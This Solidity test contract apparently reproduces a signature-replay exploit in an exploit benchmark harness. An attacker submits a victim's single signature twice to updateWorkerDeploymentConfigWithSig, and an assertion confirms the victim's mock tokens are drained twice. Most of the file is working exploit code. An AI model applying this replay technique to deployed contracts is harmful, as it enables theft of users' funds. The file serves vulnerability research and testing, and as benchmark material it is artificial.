// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_268_L13_r1 is ExhibitHarness {
    address private victim;
    address private attacker;
    bytes32 private requestId;

    uint256 private constant PK = 0xA11CE;
    uint256 private constant COST = 100 ether;
    bytes32 private constant PID = bytes32(uint256(0x123456));
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER = "app.crestal.network";

    function exploit() internal override {
        victim = vm.addr(PK);
        attacker = address(0xB0B);

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();
        _register();

        bytes memory sig = _sign();
        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.startPrank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), PID, requestId, PROPOSAL, sig
        );
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), PID, requestId, PROPOSAL, sig
        );
        vm.stopPrank();

        assertEq(
            mockToken.balanceOf(victim),
            beforeBal - 2 * COST,
            "victim not drained by replayed signature"
        );
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(victim, 1000 ether);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(victim);
        requestId = blueprint.createAgentWithToken(
            PID, PROPOSAL, workerAddress, SERVER, address(mockToken)
        );
    }

    function _register() private {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PID, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
